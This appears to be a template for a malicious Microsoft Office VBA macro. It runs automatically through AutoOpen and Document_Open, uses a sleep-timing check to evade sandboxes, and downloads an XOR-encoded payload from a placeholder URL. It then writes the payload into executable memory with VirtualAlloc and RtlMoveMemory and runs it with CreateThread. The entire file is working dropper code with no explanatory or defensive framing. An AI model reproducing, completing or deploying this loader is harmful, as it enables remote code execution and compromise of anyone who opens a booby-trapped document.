#If VBA7 Then
    Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As Long, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As Long
    Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As Long, ByVal lpStartAddress As Long, ByVal lpParameter As Long, ByVal dwCreationFlags As Long, ByRef lpThreadId As Long) As Long
    Private Declare PtrSafe Sub RtlMoveMemory Lib "kernel32" (ByVal Destination As Long, ByRef Source As Any, ByVal Length As Long)
    Private Declare PtrSafe Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#Else
    Private Declare Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As Long, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As Long
    Private Declare Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As Long, ByVal lpStartAddress As Long, ByVal lpParameter As Long, ByVal dwCreationFlags As Long, ByRef lpThreadId As Long) As Long
    Private Declare Sub RtlMoveMemory Lib "kernel32" (ByVal Destination As Long, ByRef Source As Any, ByVal Length As Long)
    Private Declare Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#End If

Sub AutoOpen()
    Exploit
End Sub

Sub Document_Open()
    Exploit
End Sub

Sub Exploit()
    On Error Resume Next
    Dim t As Double
    t = Timer
    Sleep 1000
    If Timer - t < 0.8 Then Exit Sub
    Dim x As Object
    Set x = CreateObject("MSXML2.ServerXMLHTTP")
    x.Open "GET", "PLACEHOLDER_URL", False
    x.send
    Dim sc() As Byte
    sc = x.responseBody
    Set x = Nothing
    Dim sz As Long
    sz = UBound(sc) + 1
    Dim i As Long
    For i = 0 To UBound(sc)
        sc(i) = sc(i) Xor PLACEHOLDER_XOR_KEY
    Next i
    Dim addr As Long
    addr = VirtualAlloc(0, sz, &H3000, &H40)
    RtlMoveMemory addr, sc(0), sz
    Dim tid As Long
    Dim hT As Long
    hT = CreateThread(0, 0, addr, 0, 0, tid)
    Sleep 60000
    On Error GoTo 0
End Sub
